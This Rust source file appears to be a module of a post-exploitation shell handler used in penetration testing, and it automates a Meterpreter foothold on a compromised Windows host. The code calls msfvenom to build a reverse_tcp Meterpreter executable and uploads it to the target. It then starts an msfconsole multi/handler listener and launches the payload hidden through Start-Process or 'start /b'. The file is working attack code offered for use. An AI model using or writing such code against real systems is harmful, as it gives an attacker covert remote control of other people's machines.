//! Module: spawn a Meterpreter session on a Windows target (disabled in OSCP-safe mode).

use std::sync::atomic::{AtomicBool, Ordering};

use crate::core::App;
use crate::error::Result;
use crate::modules::{wrong_os, Module};
use crate::session::Os;
use crate::transfer::open::open_command_in_terminal;

/// Build a Meterpreter payload with local msfvenom and run it.
pub struct Meterpreter {
    enabled: AtomicBool,
}

impl Meterpreter {
    /// Create an enabled module instance.
    pub fn new() -> Self {
        Meterpreter {
            enabled: AtomicBool::new(true),
        }
    }
}

impl Default for Meterpreter {
    fn default() -> Self {
        Meterpreter::new()
    }
}

impl Module for Meterpreter {
    fn name(&self) -> &'static str {
        "meterpreter"
    }

    fn category(&self) -> &'static str {
        "Misc"
    }

    fn description(&self) -> &'static str {
        "Spawn a Meterpreter session"
    }

    fn enabled(&self) -> bool {
        self.enabled.load(Ordering::Relaxed)
    }

    fn set_enabled(&mut self, enabled: bool) {
        self.enabled.store(enabled, Ordering::Relaxed);
    }

    fn run(&self, app: &mut App, session_id: u32, args: &str) -> Result<()> {
        let Some(meta) = app.session_meta(session_id) else {
            return Ok(());
        };
        if meta.os != Some(Os::Windows) {
            return wrong_os(app, "Windows");
        }
        if !crate::platform::has_binary("msfvenom") {
            app.logger
                .error("'msfvenom' not found locally. Install Metasploit to use this module.");
            return Ok(());
        }
        if !crate::platform::has_binary("msfconsole") {
            app.logger
                .warn("'msfconsole' not found locally; you'll need to start the handler manually");
        }
        let mut port: u16 = 5555;
        let mut host = app
            .session_local_host(session_id)
            .unwrap_or_else(|| "127.0.0.1".to_string());
        let tokens: Vec<&str> = args.split_whitespace().collect();
        let mut index = 0;
        while index < tokens.len() {
            match tokens[index] {
                "-p" | "--port" => {
                    index += 1;
                    if let Some(value) = tokens.get(index) {
                        match value.parse::<u16>() {
                            Ok(value) => port = value,
                            Err(_) => {
                                app.logger.error(&format!("Invalid port: {value}"));
                                return Ok(());
                            }
                        }
                    }
                }
                "-H" | "--host" | "--lhost" => {
                    index += 1;
                    if let Some(value) = tokens.get(index) {
                        host = value.to_string();
                    }
                }
                _ => {}
            }
            index += 1;
        }
        let arch = if meta.arch == "x64-based_PC" {
            "x64/"
        } else {
            ""
        };
        let payload_path = std::env::temp_dir().join(format!(
            "penelope-msf-{}.exe",
            crate::util::rand_alpha(8).unwrap_or_else(|_| "payload".to_string())
        ));
        let payload_name = format!("windows/{}meterpreter/reverse_tcp", arch);
        let status = std::process::Command::new("msfvenom")
            .args([
                "-p",
                &payload_name,
                &format!("LHOST={host}"),
                &format!("LPORT={port}"),
                "-f",
                "exe",
                "-o",
            ])
            .arg(&payload_path)
            .status();
        match status {
            Ok(s) if s.success() => {}
            Ok(_) => {
                app.logger.error("Cannot create meterpreter payload");
                return Ok(());
            }
            Err(e) => {
                app.logger.error(&format!("Cannot execute msfvenom: {e}"));
                return Ok(());
            }
        }
        match std::fs::read(&payload_path) {
            Ok(data) => {
                let filename = payload_path
                    .file_name()
                    .map(|n| n.to_string_lossy().into_owned())
                    .unwrap_or_else(|| "meterpreter.exe".to_string());
                let _ = std::fs::remove_file(&payload_path);
                app.queue_session_task(
                    session_id,
                    crate::session::Task::UploadPrepared {
                        files: vec![crate::session::UploadFile {
                            filename: filename.clone(),
                            data,
                            is_archive: false,
                        }],
                        remote_dir: Some(meta.cwd.clone()),
                        mcp: None,
                        follow_up: None,
                    },
                );
                let handler_cmd = format!(
                    "msfconsole -x \"use exploit/multi/handler; set payload {}; set LHOST {}; set LPORT {}; run\"",
                    payload_name, host, port
                );
                if let Err(e) = open_command_in_terminal(&handler_cmd) {
                    app.logger
                        .warn(&format!("Could not open a terminal for the handler: {e}"));
                }
                let remote = format!("{}/{}", meta.cwd, filename);
                let start = if app.session_is_psh(session_id) {
                    format!("Start-Process -WindowStyle Hidden \"{}\"", remote)
                } else {
                    format!("start /b \"\" \"{}\"", remote)
                };
                app.session_push_exec_print(session_id, &start);
            }
            Err(e) => app.logger.error(&format!("Cannot read payload: {e}")),
        }
        Ok(())
    }
}
